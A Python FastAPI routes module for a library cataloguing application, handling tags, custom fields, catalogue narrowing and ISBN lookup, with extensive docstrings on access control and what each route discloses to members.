"""The book routes: listing, adding and editing, the trash, merging duplicates, lookup and search,
exports, tags, custom fields, notes, series and authors.
"""

import asyncio
import contextlib
import csv
import html
import io
import logging
from collections.abc import Awaitable, Callable, Iterable, Iterator
from concurrent.futures import Future, wait
from contextlib import contextmanager
from datetime import UTC, date, datetime
from enum import StrEnum
from functools import partial
from itertools import groupby
from operator import attrgetter
from typing import Annotated, Any, Final, Literal, NamedTuple, NoReturn, Protocol, cast

from fastapi import (
    APIRouter,
    Depends,
    File,
    HTTPException,
    Query,
    Response,
    UploadFile,
    status,
)
from fastapi.exceptions import RequestValidationError
from fastapi.responses import StreamingResponse
from pydantic import TypeAdapter, ValidationError
from sqlalchemy import ColumnElement, func, nullslast, or_, select
from sqlalchemy.exc import IntegrityError
from sqlalchemy.orm import Query as RowQuery
from sqlalchemy.orm import Session, joinedload

import accession
import added
import authority
import book_columns
import catalogue
import catalogue_access
import circulation
import cover_store
import covers
import custom_fields
import ddc
import deadline
import digital_loans
import downloads
import evidence
import fees
import file_references
import folding
import google_books
import highlights
import identity
import isbn as isbn_utils
import koreader_highlights
import lending
import logs
import marc
import metadata
import open_access
import openurl
import pending_headings
import printing
import recognition
import record_sets
import settings_store
import tallies
import vocabularies
import vocabulary_copy
from auth import enrolled_station, require_admin, station_route
from authors import AUTHOR_NAME_MAX, MATCHERS, MatcherName
from authorship import (
    AuthorNotFound,
    Authorship,
    DecisionStands,
    IdentifierConflict,
    RecordedAssertions,
)
from categories import join_categories
from classifications import add_headings, bounded_headings, unknown_schemes
from database import Base, hold_book_ceilings, hold_instances, on_commit, on_rollback
from dependencies import (
    BookForAdmin,
    BookForOwner,
    BookForRead,
    BookForWrite,
    BookInTrash,
    BookToLose,
    CurrentUser,
    DbSession,
    DivisionList,
    HeadingList,
    Paging,
    RowId,
    TagIdList,
    owns_or_administers,
    row_ids,
)
from dependencies import divisions as parse_divisions
from dependencies import headings as parse_headings
from enums import (
    EXPORT_MEDIA_TYPES,
    AuthorityScheme,
    AuthoritySupplier,
    BookCondition,
    BookFormat,
    BookIdentifierScheme,
    BookOrigin,
    BookSort,
    BulkAction,
    CatalogueSource,
    CollectionAccess,
    ExportFormat,
    HeadingUse,
    LabelKind,
    LendingWillingness,
    LinkRelationship,
    Locale,
    OwnershipStatus,
    ReadStatus,
    SettingKey,
    TagCategory,
    WithdrawalReason,
)
from errors import a_lost_race_answers_409
from fields import Fields
from identifiers import add_identifiers
from lending import Loans
from logvalues import clipped
from models import (
    AUTHOR_KEY_MAX,
    AUTHOR_LINE_MAX,
    CLASSIFICATION_SCHEME_CODE_MAX,
    DIGITAL_REFERENCE_PATH_MAX,
    ISBN_MAX,
    LOCATION_MAX,
    MAX_COVER_IMAGES_PER_BOOK,
    MAX_ONLINE_LINKS_PER_BOOK,
    MAX_SERIES_INDEX,
    PURCHASE_SOURCE_MAX,
    QUOTE_TEXT_MAX,
    SERIES_NAME_MAX,
    TITLE_MAX,
    VOCABULARY_LABEL_MAX,
    AccessRequest,
    AuthorIdentifier,
    Book,
    BookIdentifier,
    Classification,
    Collection,
    CoverImage,
    CustomField,
    DigitalReference,
    Highlight,
    ImportBatch,
    Instance,
    Note,
    OnlineLink,
    PendingHeading,
    Quote,
    ReadingProgress,
    RecordSet,
    Tag,
    User,
    book_tags,
    children_of_instances,
    harvested_is_nobodys_and_public,
    highlight_visible_to,
    note_visible_to,
)
from open_access import OpenAccessError
from ratelimit import (
    authority_limiter,
    cover_backfill_limiter,
    export_limiter,
    heading_suggest_limiter,
    metadata_limiter,
)
from reading import Reading, Records
from refusals import refuses
from schemas import (
    DUPLICATE_BOOKS_SHOWN,
    MAX_DIGITAL_REFERENCES_PER_BOOK,
    MAX_ROW_ID,
    MERGE_BOOKS_MAX,
    POPPED_BEFORE_THE_ASSIGNMENT,
    POPPED_BEFORE_THE_CONSTRUCTOR,
    SELECTION_MAX,
    AccessDecision,
    AccessRequestOut,
    AlreadyHeldOut,
    AuthorBatchMergeOut,
    AuthorIdentifierOut,
    AuthorIdentifierRequest,
    AuthorityCandidateOut,
    AuthorityDisagreementOut,
    AuthorMergeBatchRequest,
    AuthorMergeRequest,
    AuthorOut,
    AuthorSuggestionOut,
    AuthorWikipediaOut,
    BookCreate,
    BookDetailsUpdate,
    BookDiscussUpdate,
    BookEnrichmentOut,
    BookIdentifierIn,
    BookLookup,
    BookMatch,
    BookOut,
    BookRatingUpdate,
    BookSearchOut,
    BookStatusUpdate,
    BulkRequest,
    BulkResult,
    ClassificationFacets,
    ClassificationIn,
    ClassificationOut,
    CollectionAssign,
    ConfirmedIdentifierOut,
    CopyCreate,
    CoverBackfillOut,
    CoverImageOut,
    CustomFieldCreate,
    CustomFieldOut,
    CustomFieldRename,
    CustomFieldValueOut,
    CustomFieldValueUpdate,
    DeskCopyOut,
    DigitalReferenceIn,
    DigitalReferenceOut,
    DivisionFacetOut,
    DuplicateGroup,
    DuplicateMember,
    DuplicateReport,
    HeadingFacetOut,
    HighlightImportOut,
    HighlightOut,
    HighlightSharingIn,
    HoldersIn,
    HoldersOut,
    IdentifierBackfillOut,
    KoreaderImportIn,
    LocationOut,
    MergeRequest,
    MissingDigitalReferenceOut,
    NarrowableCatalogue,
    NoteCreate,
    NoteOut,
    OwnershipUpdate,
    Page,
    PrivacyUpdate,
    ProgressCreate,
    ProgressOut,
    PurgeResult,
    QuoteCreate,
    QuoteOut,
    QuoteWithBookOut,
    RefusedAssertionOut,
    RelinkRequest,
    ScannedListIn,
    ScannedListOut,
    SeriesOut,
    SuggestingVocabularyOut,
    SweepIn,
    SweepOut,
    TagCreate,
    TagOut,
)
from schemas.common import one_line
from schemas.desk import SCAN_MAX
from schemas.open_access import LibraryLinkOut, OpenAccessAcceptIn, OpenAccessOfferOut, OpenCopyOut
from schemas.record_set import RecordSetWithdrawStepOut
from serialisation import book_to_out, books_to_out, desk_copies, suggested_tag_ids
from shelf import (
    BookFilters,
    Loading,
    Shelf,
    described_beyond_its_adder,
    describes_beyond_its_adder,
    order_for,
)
from shelving import Shelving
from tags import MAX_TAGS_PER_BOOK, Mint, Naming, Vocabulary, attach
from uploads import read_image_upload

logger = logging.getLogger("endpaper.books")

router = APIRouter(prefix="/api/books", tags=["books"])


# ── Tags and lookup ───────────────────────────────────────────────────────────


@router.get("/tags", response_model=list[TagOut])
@station_route
def list_tags(db: DbSession, current_user: CurrentUser) -> list[TagOut]:
    """The curated vocabulary plus the invented tags this member can already see.

    **Not every tag the library holds.** A tag carries no member of its own, so
    what decides who may be told it exists is the books carrying it: this
    answers with the seeded vocabulary, which is published in the source, plus
    every tag on a book the caller can see. An invented tag whose only books
    are other people's private ones is absent, because listing it would publish
    a name somebody typed against a book this caller may not read.

    The **client** decides the order the groups appear in (`TAG_CATEGORY_ORDER`
    in the frontend), because that is a presentation decision and it needs the
    same order in three places. This orders by name within the group so the
    response is deterministic. The order a reader sees is the client's too:
    `frontend/src/lib/nameOrder.ts` re-sorts with a collator, because no SQL
    fold moves `Ä`.

    `book_count` is one grouped query for the whole list rather than one per
    tag: this is fetched on nearly every page, so an N+1 here is an N+1
    everywhere. It is the same query the row filter reads, so the number and
    the presence of the row cannot disagree.
    """
    # `tags.Vocabulary` and not a clause here, because this route is not the
    # only reader: the lookup and the search feed the whole table into
    # `suggested_tag_ids`, which puts tag **ids** on the wire. Filtering here
    # alone would hand a client an id it could no longer name.
    vocabulary = Vocabulary.seen_by(db, current_user.id)
    counts = vocabulary.counts
    return [
        TagOut(
            id=tag.id,
            name=tag.name,
            category=TagCategory(tag.category),
            # Straight off the row: `KnownTagKey` forgets a key this version
            # has never heard of, so one costs that tag its translation rather
            # than 500ing a list drawn on nearly every page.
            key=tag.key,
            is_predefined=tag.is_predefined,
            book_count=counts.get(tag.id, 0),
        )
        for tag in vocabulary.listable()
    ]


@router.post("/tags", response_model=TagOut, status_code=status.HTTP_201_CREATED)
def create_tag(payload: TagCreate, db: DbSession, current_user: CurrentUser) -> Tag:
    """Invent a tag.

    Any member, not just an admin. Public books are a shared shelf that anyone
    may curate, and a vocabulary only an admin can extend is a vocabulary
    nobody uses.

    Matched case-insensitively against what already exists, so "Cookbooks" and
    "cookbooks" cannot both appear. A collision returns the existing tag rather
    than a 409: somebody typing a name that is already there wants that tag,
    and an error would send them to find it by hand.

    **A tag invented here is not in `GET /api/books/tags` until a book the
    caller can see carries it**, which is that route's rule and not an
    omission: a tag on no book is a name and nothing else, and publishing it to
    the whole library is the disclosure this route's two step use was part of.
    Putting it on a book is what makes it part of the vocabulary, and the
    clients do that in the same gesture.
    """
    # The fold, the order a case differing pair is resolved in, the
    # normalisation and the ceiling are `tags.py`'s, and every writer asks the
    # same Mint for them. **What stays here is the commit**, which is the one
    # thing about that module's shape that cannot move: an import needs the same
    # primitive inside a transaction it commits once, at the end of the file.
    minted = Mint(db).get_or_mint(payload.name)
    if minted is None:
        # `TagCreate.tidy` refuses a name that normalises to nothing before this
        # is reached and this Mint carries no budget, so nothing left can answer
        # None. It is handled rather than asserted because the Mint is one
        # function for two callers and the other has no schema in front of it.
        #
        # **400 and not 422**, although an empty name is what 422 is for: the
        # committed schema types a 422 `detail` as the array of validation
        # entries FastAPI sends, so a sentence under that status is read by a
        # generated client as a list. `tests/test_errors.py` holds that rule and
        # is what caught this line.
        raise HTTPException(status_code=400, detail="A tag needs a name.")

    db.commit()
    db.refresh(minted)
    return minted


@router.delete("/tags/{tag_id}", status_code=status.HTTP_204_NO_CONTENT)
@refuses(404)
def delete_tag(
    tag_id: RowId,
    db: DbSession,
    current_user: Annotated[User, Depends(require_admin)],
) -> None:
    """Remove a tag the library invented, and take it off every book.

    **Admin only, and deliberately asymmetric with creating one.** Creating a
    tag is additive and reversible by deleting it, so it is open to everyone.
    Deleting one is neither: it strips the tag from every book in the house at
    once, there is no undo for it as there is for a deleted book, and `Tag`
    records nobody as its author. One member should not be able to quietly
    unpick the shared vocabulary.

    A seeded tag is refused rather than deleted. `seed_tags()` runs at every
    boot and would put it straight back, so the delete would appear to work
    and then quietly undo itself at the next restart.

    Declared before `/{book_id}`: two segments, but the ordering is what keeps
    that true if either path is later reshaped.
    """
    tag = db.get(Tag, tag_id)
    if tag is None:
        raise HTTPException(status_code=404, detail="Tag not found")
    if tag.is_predefined:
        raise HTTPException(
            status_code=400,
            detail="That tag is part of the built-in list and cannot be removed.",
        )

    # The association rows go with it. `book_tags` has ON DELETE CASCADE, but
    # SQLite only enforces foreign keys when the pragma is on, so the rows are
    # cleared here rather than trusted to the database.
    db.execute(book_tags.delete().where(book_tags.c.tag_id == tag_id))
    db.delete(tag)
    db.commit()


# ── Custom fields ─────────────────────────────────────────────────────────────
#
# The Library's own facts about a Book, defined once here and filled in per Book
# at `/{book_id}/custom-fields` further down. Declared **before** `/{book_id}`,
# like the tag routes above and for the same reason: FastAPI matches in
# declaration order, and reversing them makes the first of these a request for
# the book with id "custom-fields".
#
# Under `/api/books` rather than under `/api/settings`, because that is where
# `/tags` already is and this is the same kind of thing: a Library wide
# vocabulary that only means anything on a Book.


def _no_such_custom_field() -> HTTPException:
    """The answer for a field that is absent, and for one this Member may not
    be told about.

    **Identical on purpose**, which is `dependencies._not_found` one level out:
    a 403 would confirm that a field at this id exists, which is exactly what
    `fields.Fields` withholds.
    """
    return HTTPException(status_code=404, detail="Custom field not found")


def _custom_field(field_id: int, fields: Fields) -> CustomField:
    """The definition at this id, if this Member may be told it exists.

    **This is a privacy question, and this docstring said it was not.** It was
    right while every Member could list every definition: the list was the
    disclosure, so an id oracle beside it gave nothing away. Once
    `list_custom_fields` is scoped, an ungated resolver is the whole leak back,
    because the two doors it serves both answer with the field's `name`:
    renaming a guessed id to itself reads the name off the 200, and
    `PUT /{book_id}/custom-fields/{field_id}` returns the Book's whole list
    with `name` on every entry. `fields.Fields.addressable` records the rest.

    The absent id and the hidden one get the same 404, so the two cannot be
    told apart **in the body or on a clock**: `Fields.resolve` asks the gate
    before it reads the row and reads it whatever the gate said, which is
    `disclosure.Disclosure.resolve` and is counted at every id door by
    `tests/test_disclosure.py`.
    """
    field = fields.resolve(field_id)
    if field is None:
        raise _no_such_custom_field()
    return field


def _custom_field_out(field: CustomField, fields: Fields, is_admin: bool) -> CustomFieldOut:
    """One definition as it looks to the Member asking.

    **The two gates `rename_custom_field` applies, in the same order and from
    the same `Fields`.** `addressable` first, because an admin is not exempt
    from it: the delete is the ungated door and this one is not, so a field
    whose every value sits on Books the admin cannot see is a 404 to them and
    drawing a rename control for it would be an offer the server refuses.
    Then the admin arm, which is the route's and not the class's, for the
    reason `Fields.renamable` gives: that class is built from a viewer id and
    knows nothing about roles.

    **Written as the whole conjunction rather than leaning on `renamable`
    already asking `addressable`.** It does, so the left hand side is
    redundant for a non admin and load bearing for an admin, and spelling out
    only the half that is needed is how the admin arm would quietly widen past
    the gate it has to stay behind.

    One `Fields` across the whole list, so the cost is **constant in the number
    of definitions**: every read on that class is lazy and cached for the
    instance, so twenty five definitions issue what one does.

    **No statement count and no bound is written here, deliberately, and the
    figure in this spot has been wrong twice.** The arms differ by what carries
    a field, so there is no single figure to quote; and the only statement
    counting arm in this area pins a **parity** between two paths rather than
    this route's total, so nothing in the tree would catch a third wrong
    number. A bound stated and unarmed is the shape that stops guarding without
    ever failing.

    What is true without a number: `renamable` reaches the author read where
    the rule short circuits on a field the viewer already has a value in,
    which is the ordinary page, so this list costs **more** than it did, and
    the increase does not grow with the vocabulary. Count it against the pre
    branch shape with an arm before quoting a bound again.
    """
    return CustomFieldOut(
        id=field.id,
        name=field.name,
        kind=field.kind,
        renamable=fields.addressable(field.id) and (is_admin or fields.renamable(field.id)),
    )


def _any_custom_field(field_id: int, db: Session) -> CustomField:
    """The definition at this id whoever may see it, for the admin delete alone.

    **Deliberately ungated, and named so that the gated spelling is the
    ordinary one.** `Shelving.resolve` makes the same exemption for the same
    reason: an admin has no privilege over another member's Private Books, so
    gating this would leave a field whose every value sits on those Books
    undeletable for good. Here that is sharper than it is for a collection,
    because the vocabulary has a ceiling of 25 and the delete is the only verb
    that frees a slot in it.
    """
    field = db.get(CustomField, field_id)
    if field is None:
        raise _no_such_custom_field()
    return field


@router.get("/custom-fields", response_model=list[CustomFieldOut])
def list_custom_fields(db: DbSession, current_user: CurrentUser) -> list[CustomFieldOut]:
    """Every field this library may tell you about, in the order it defined them.

    **Not every field it keeps.** A field is listed when a book you can see
    holds a value in it, when a book in your trash does, or when no book at all
    does. A field whose every value sits on books you cannot see is absent, and
    naming it by id is a 404. `fields.Fields` holds the three arms and what
    they cost.

    **No usage count**, unlike `GET /api/books/tags`. A count of the books
    carrying a field is a disclosure: it is drawn from books the caller may not
    see, so it would have to be scoped to the viewer, and a viewer scoped
    number in a confirmation dialog would then understate what deleting the
    field is about to destroy. Neither number is worth having, so the
    confirmation says "every book" instead. `docs/security.md` records it.

    **Each row says whether you may rename it.** Every field reaching this list
    is addressable to you by construction, since `listable` and `addressable`
    ask the same predicate, so what `renamable` adds is the author arm and the
    admin one. `schemas/custom_field.CustomFieldOut` records why that is a
    boolean rather than the author's member id.

    **On this list a false `renamable` is a fact about another Member**, and it
    is a disclosure rather than a convenience. The other two causes cannot
    reach here, since every listed row is addressable and an admin is never
    refused the author arm, so for a Member who is not an admin the flag reads
    exactly "somebody else defined this". Learning that used to take a rename
    request and its 403; it is now on every page load.

    **No application log records any of it, and the access log this project's
    own serving command produces records every request, so what the change
    removes is the one line that was distinctive.** A refusal on a path normal
    use never produces, carrying the field id, becomes the request every
    settings page load makes. Observability is therefore **not** unchanged, and
    a sentence saying nothing is logged reads as though it were. Nothing here
    claims anything about what a deployment's ingress keeps, which a published
    file cannot know. `docs/security.md` carries the row.
    """
    fields = Fields.seen_by(db, current_user.id)
    return [_custom_field_out(row, fields, current_user.is_admin) for row in fields.listable()]


@router.post("/custom-fields", response_model=CustomFieldOut, status_code=status.HTTP_201_CREATED)
def define_custom_field(
    payload: CustomFieldCreate, db: DbSession, current_user: CurrentUser
) -> CustomFieldOut:
    """Define a field for the whole library.

    Any member, like `create_tag` and for the same reason: public books are a
    shared shelf that anyone may curate, and a vocabulary only an admin can
    extend is a vocabulary nobody uses. Defining one is additive and changes no
    book.

    A name that already exists, in any capitalisation, returns that field
    rather than a 409: somebody typing a name that is already there wants that
    field. Past `MAX_CUSTOM_FIELDS` it refuses with 409.

    **The caller is recorded as the definer**, and that is what makes two
    other things work: the field stays on their own settings page whatever
    carries it, and they may rename it. `fields.Fields` holds both. The
    collision above takes no authorship: a second member typing an existing
    name gets the row and not a stake in it.

    **So `renamable` on the answer is not always true**, and the collision is
    the case that makes it worth computing rather than asserting: a member who
    retypes somebody else's name is handed that row and may not rename it, and
    a member who retypes the name of a field hidden from them is handed a row
    they cannot address at all. Both are the open door
    `fields.Fields` records under "uniqueness is whole table of necessity";
    this reports them rather than closing them.

    **For an admin those two causes do not collide, and that is a disclosure
    rather than a symmetry.** The sentence above reads as though the collision
    kept both quiet, and it does keep them quiet for everybody else. The admin
    arm means the author half never refuses, so a false `renamable` tells an
    admin exactly one thing: a field by that name exists and every value in it
    sits on Books they cannot see. One request and no write, where the same
    conclusion used to take a define and then a rename.

    **And nothing bounds the guessing**: no rate limiter on this route, no
    counter anywhere, so a dictionary of candidate names can be walked at one
    request each. That is what makes it enumeration rather than one bit about
    a name the caller already had.

    **No application log records any of it, and the access log this project's
    own serving command produces records every request, so what the change
    removes is the one line that was distinctive.** A distinctive refusal
    becomes a request indistinguishable from a legitimate define. Nothing here
    claims anything about what a deployment's ingress keeps.
    `docs/security.md` carries the row.

    **Where the `Fields` is constructed is not load bearing**, which is worth
    saying because it reads as though it were. Autoflush puts the pending row
    in the table before any arm reads it, and the arm for a definition no Book
    carries admits it either way, so warming every cache before the commit
    answers the same. Driven both ways; nothing reds.
    """
    try:
        field = custom_fields.define(db, payload.name, payload.kind, current_user.id)
    except custom_fields.Refused as refusal:
        raise HTTPException(status_code=409, detail=str(refusal)) from refusal
    db.commit()
    db.refresh(field)
    fields = Fields.seen_by(db, current_user.id)
    return _custom_field_out(field, fields, current_user.is_admin)


@router.patch("/custom-fields/{field_id}", response_model=CustomFieldOut)
@refuses(403, 404)
def rename_custom_field(
    field_id: RowId,
    payload: CustomFieldRename,
    db: DbSession,
    current_user: CurrentUser,
) -> CustomFieldOut:
    """Rename a field. Every value under it is kept.

    That is the schema rather than this handler: values reference the
    definition by id, so nothing about them mentions the name. `custom_fields.rename`
    records why renaming onto an existing name is refused instead of merged.

    **404 for a field you may not be told about**, which is the answer an
    absent id already gives: see `fields.Fields.addressable`.

    **403 for a field somebody else defined**, and the two refusals are
    different on purpose. The 404 withholds that a row exists; by the time
    this one can fire, `addressable` has already said it does, so saying
    whose it is adds nothing the caller did not have. `fields.Fields.renamable`
    holds the rule, including why a field with no author is renamable by
    anybody: that is every field defined before the column existed, and a
    refusal there would have taken the verb away from an entire existing
    vocabulary on the morning of the upgrade.

    **An admin may rename any field they can address**, for the reason the
    delete below is admin only: a Library wide vocabulary with a ceiling of 25
    needs somebody who can repair a name whose author is unreachable.

    **It is not the same exemption, and calling it that overstates it.** The
    delete is deliberately ungated, so it reaches a field whose every value
    sits on Books the admin cannot see; this is gated on `addressable` like
    every other id door here. So for a field hidden from every admin, the only
    verb left is the delete, which destroys every value under the row. The
    valve for a Member who has defined the whole vocabulary is therefore
    repair where the field is visible and destruction where it is not.

    **Logged, like the delete beside it.** The log line predates the author
    column and is not replaced by it: the column says who may rename, and the
    line says who did, which for an admin rename is a different person.

    **The two refusals here are the whole of what `CustomFieldOut.renamable`
    publishes**, and the client draws its control from that rather than
    deriving one. A client that has gone stale still reaches them, which is
    why the refusal is worded for a reader: hiding a control is advice and
    this is the guarantee.
    """
    # One `Fields` for both questions, which is that class's own rule: a
    # second instance here would re-issue every arm the resolver had just
    # paid for, and `renamable` asks `addressable` again by construction.
    fields = Fields.seen_by(db, current_user.id)
    field = _custom_field(field_id, fields)
    if not current_user.is_admin and not fields.renamable(field_id):
        raise HTTPException(
            status_code=403,
            detail="Only the member who defined this field can rename it.",
        )
    was = field.name
    try:
        custom_fields.rename(db, field, payload.name)
    except custom_fields.Refused as refusal:
        raise HTTPException(status_code=409, detail=str(refusal)) from refusal
    db.commit()
    db.refresh(field)
    logger.info(
        "Account %d renamed custom field %r to %r",
        current_user.id,
        was,
        field.name,
        extra=logs.event("custom_field.renamed", field_id=field.id),
    )
    # The same `Fields` the two gates above were asked of. A rename moves
    # neither authorship nor what carries the field, so nothing it cached has
    # gone stale, and a second instance would re-issue every arm.
    return _custom_field_out(field, fields, current_user.is_admin)


@router.delete("/custom-fields/{field_id}", status_code=status.HTTP_204_NO_CONTENT)
@refuses(404)
def delete_custom_field(
    field_id: RowId,
    db: DbSession,
    current_user: Annotated[User, Depends(require_admin)],
) -> None:
    """Remove a field, and its value on every book.

    **Admin only, and deliberately asymmetric with defining one**, which is the
    same split `delete_tag` makes. Defining a field is additive and reversible
    by deleting it. Deleting one destroys, in one request and with no undo,
    something every member of the house typed by hand, on books the caller
    cannot necessarily see. The row records who **defined** it, which is who
    may rename it, and that is not an owner of the content under it: the
    values were typed by everybody, so there is still nobody to ask.

    It is the sharper case of the two: deleting a tag takes a label off a book,
    and deleting a field takes the **content** a member wrote.

    **The one door taking a field id that is not scoped to the caller**, and
    deliberately: gating it would leave a field whose every value sits on books
    the admin cannot see undeletable for good. `_any_custom_field` carries the
    rest.

    204, like `delete_tag`, and the number of values removed goes to the log
    rather than to the caller. See `list_custom_fields` for why no count is
    published.
    """
    field = _any_custom_field(field_id, db)
    name = field.name
    removed = custom_fields.remove(db, field)
    db.commit()
    logger.info(
        "Deleted custom field %r and %d value(s) under it",
        name,
        removed,
        extra=logs.event("custom_field.deleted", field_id=field_id, values=removed),
    )


#: The per request narrowing, as the lookup and the search take it.
#:
#: **Bounded by the roster's size**, so a query string repeating one name cannot
#: grow the set the server builds from it. Absent asks the standing plan, and
#: there is no empty value to send: the narrowed constructors refuse an empty set.
_Only = Annotated[
    list[CatalogueSource] | None,
    Query(
        max_length=len(CatalogueSource),
        description=(
            "Library mode only. Ask only these catalogues, for this request and no other. "
            "Each must be one this Library asks for this kind of request, or the request is refused."
        ),
    ),
]


@router.get("/lookup/catalogues", response_model=list[NarrowableCatalogue])
@refuses(403)
@station_route
def list_narrowable_catalogues(db: DbSession, current_user: CurrentUser) -> list[NarrowableCatalogue]:
    """The catalogues a cataloguer may narrow one lookup or search to.

    **Library mode only, refused with the narrowing's own 403**, because a
    household is never offered the narrowing and this list exists to offer it.
    Read off the plan in force rather than the stored one, so a source with no
    key is not offered: naming it would be refused.

    Declared before `/{book_id}`, like `/export`.
    """
    if not settings_store.library_mode(db):
        raise HTTPException(
            status_code=status.HTTP_403_FORBIDDEN,
            detail=catalogue_access.NARROWING_NEEDS_LIBRARY_MODE,
        )
    plan = settings_store.catalogue_sources(db)
    lookups = frozenset(plan.lookup_chain)
    searches = frozenset(plan.searched_harder)
    return [
        NarrowableCatalogue(
            source=source, answers_lookup=source in lookups, answers_search=source in searches
        )
        for source in plan.asked
    ]


@router.get("/lookup", response_model=BookLookup)
@refuses(403, 404)
@station_route
async def lookup_isbn(
    db: DbSession,
    current_user: CurrentUser,
    isbn: Annotated[str, Query(min_length=10, max_length=ISBN_MAX)],
    only: _Only = None,
) -> BookLookup:
    # Validated before either upstream is called: a misread barcode would
    # otherwise cost two network round trips to learn nothing.
    #
    # **And before the budget is charged, which is the ordering `refresh_metadata`
    # already had and this route did not.** A value that reaches no catalogue must
    # not spend a Member's metadata allowance: three barcodes misread in a row
    # would otherwise leave them rate limited on the next one that was fine.
    canonical = isbn_utils.parse(isbn)
    if canonical is None:
        raise HTTPException(
            status_code=400,
            detail="Not a valid ISBN. Check the digits and try again.",
        )

    # Narrowed only when asked, and the narrowed door refuses a name outside the
    # plan in force rather than dropping it: see `catalogue_access._narrowed_access`.
    enquiry = (
        catalogue_access.Enquiry.for_a_narrowed_lookup(db, member=current_user.username, only=frozenset(only))
        if only
        else catalogue_access.Enquiry.for_a_member_request(db, member=current_user.username)
    )
    result = await enquiry.lookup(canonical)
    _count_the_lookup(db, result)
    if not result.found:
        raise _lookup_failure(result)

    assert result.record is not None  # noqa: S101  narrowing, not validation
    record = result.record
    # Built here rather than left to the schema so the same objects feed the tag
    # suggestion and the response, and the two cannot disagree about what the
    # catalogues said.
    classifications = bounded_headings(record.headings)
    # The tags this caller may be told about, not the table: a suggestion is a
    # tag **id** on the wire, so an unfiltered feed here would pre-select an id
    # the list route no longer names. `tags.Vocabulary` is the one answer.
    all_tags = Vocabulary.seen_by(db, current_user.id).listable()
    return BookLookup(
        **record.as_lookup(),
        classifications=classifications,
        suggested_tag_ids=suggested_tag_ids(record.subject_labels, classifications, all_tags),
    )


def _match_rows(matches: list[catalogue.Record], all_tags: list[Tag] | None) -> list[BookMatch]:
    """Catalogue records as search rows, dropping any the schema refuses.

    **The only place a page of `BookMatch` rows is built from third party data**,
    which is the point of the function rather than a description of it. There is
    no `ValidationError` handler in `main.py`, so a record the schema refuses
    answers **500 for the whole response** wherever the model is built in a bare
    comprehension, against one dropped row here. Every endpoint answering with
    matches inherits this guard rather than that hole.

    `evidence._bounded_match` builds the other one, from a single record, and
    drops the **field** rather than the row.

    **`title` is the one field where a record is still lost whole**, and it is
    lost before it reaches here: `metadata._merge_matches` skips a row without
    one, because a match with no title is not a candidate a member could pick.
    """
    rows: list[BookMatch] = []
    for match in matches:
        try:
            row = BookMatch(
                **match.as_match(),
                classifications=bounded_headings(match.match_headings()),
            )
        except ValidationError:
            logger.info(
                "Discarded an unusable search result from %r: %s",
                match.source,
                clipped(match),
                extra=logs.event("search_result.discarded", source=match.source),
            )
            continue
        # The record's own subjects rather than the joined string it puts on the
        # wire: splitting `categories` back apart to feed this was a round trip
        # through a separator, and the classifications come off the validated
        # model so the bounds and the tidying are not run twice.
        if all_tags is not None:
            row.suggested_tag_ids = suggested_tag_ids(match.subject_labels, row.classifications, all_tags)
        rows.append(row)
    return rows


#: How each outcome a catalogue gave counts in the lookup tallies (CAT10).
_ANSWERS: Final = {
    metadata.Outcome.FOUND: tallies.LookupAnswer.FOUND,
    metadata.Outcome.NOT_FOUND: tallies.LookupAnswer.MISSED,
}


def _count_the_lookup(db: Session, result: metadata.Lookup) -> None:
    """Count each catalogue the lookup asked, by what it answered, and commit:
    a lookup that found nothing is counted before its refusal is raised. A
    count that fails is dropped, never the lookup (`tallies.counted`).

    An outcome neither found nor missed is a catalogue that could not answer
    (`LookupAnswer.FAILED`). A cached answer asked nobody.
    """
    if result.cached:
        return
    answers = [
        (source, _ANSWERS.get(outcome, tallies.LookupAnswer.FAILED)) for source, outcome in result.attempts
    ]
    tallies.counted(db, lambda: tallies.count_lookup(db, answers, datetime.now(UTC).replace(tzinfo=None)))


def _counting(db: Session, lookup: _AskByKey) -> _AskByKey:
    """`lookup`, counting what each call asked (CAT10), for `enrich_book`, the
    third consumer of a `Lookup`: uncounted, a library that enriches reads its
    catalogues as asked less than they were.

    Counted and committed as the lookup answers, before the Book is written:
    nothing of the Book's is pending then, so the commit decides no boundary
    of the enrichment's own.
    """

    async def counted(key: str) -> metadata.Lookup:
        result = await lookup(key)
        _count_the_lookup(db, result)
        return result

    return counted


def _lookup_failure(result: metadata.Lookup) -> HTTPException:
    """Turn a failed lookup into the status and wording it deserves.

    All three used to be "Book not found for this ISBN", which sends someone to
    type a book in by hand when the honest answer is that a quota will reset in
    a few minutes. 503 rather than 404 for the two transient cases, so the
    client can offer "try again" instead of "add it manually".

    The fourth is `NO_SOURCES`, where nothing was asked at all because the
    library has switched off every catalogue that answers an ISBN. That is the
    same mistake one step further on: a 404 there reports a fact about the book
    from an app that asked nobody.

    **Here rather than in `catalogue_access`, and the split is the outcome
    set.** Three of these four are about what a catalogue answered, which is
    this handler's business. Only `NO_SOURCES` is about whether this Library may
    ask, so only that arm defers, and it defers to the sentence rather than
    re-deciding the status.
    """
    if result.outcome is metadata.Outcome.RATE_LIMITED:
        return HTTPException(
            status_code=status.HTTP_503_SERVICE_UNAVAILABLE,
            detail=(
                "The book catalogues are rate limiting us right now. Wait a minute "
                "and scan again, or add the book by hand."
            ),
        )
    if result.outcome is metadata.Outcome.UNAVAILABLE:
        return HTTPException(
            status_code=status.HTTP_503_SERVICE_UNAVAILABLE,
            detail=("Could not reach the book catalogues. Check the connection, or add the book by hand."),
        )
    if result.outcome is metadata.Outcome.NO_SOURCES:
        return catalogue_access.nothing_answers_an_isbn()
    return HTTPException(
        status_code=status.HTTP_404_NOT_FOUND,
        detail="No catalogue has a record for this ISBN.",
    )


@router.get("/already-held", response_model=AlreadyHeldOut)
@station_route
def already_held(
    db: DbSession,
    current_user: CurrentUser,
    title: Annotated[str, Query(min_length=1, max_length=TITLE_MAX)],
    author: Annotated[str | None, Query(max_length=AUTHOR_LINE_MAX)] = None,
    isbn: Annotated[str | None, Query(max_length=ISBN_MAX)] = None,
) -> AlreadyHeldOut:
    """Whether the member already has the record they are about to save.

    Asked by `recognition.Source.LOOKUP`, which reads the member's shelf alone:
    a Book held where they cannot see it answers as nothing here, as it does
    on the save, which makes the member their own Book. The bounds are `BookCreate`'s, so a
    title is compared as it would be stored.
    """
    index = recognition.Index.build(db, current_user.id, recognition.Source.LOOKUP)
    match index.recognise(title=title, author=author, isbn=isbn):
        case recognition.Seen(book_id=book_id):
            return AlreadyHeldOut(match="isbn", book_ids=[book_id])
        case recognition.Tied(book_ids=book_ids):
            return AlreadyHeldOut(match="isbn", book_ids=sorted(book_ids))
        case recognition.Resembles(book_ids=book_ids):
            return AlreadyHeldOut(match="title_author", book_ids=sorted(book_ids))
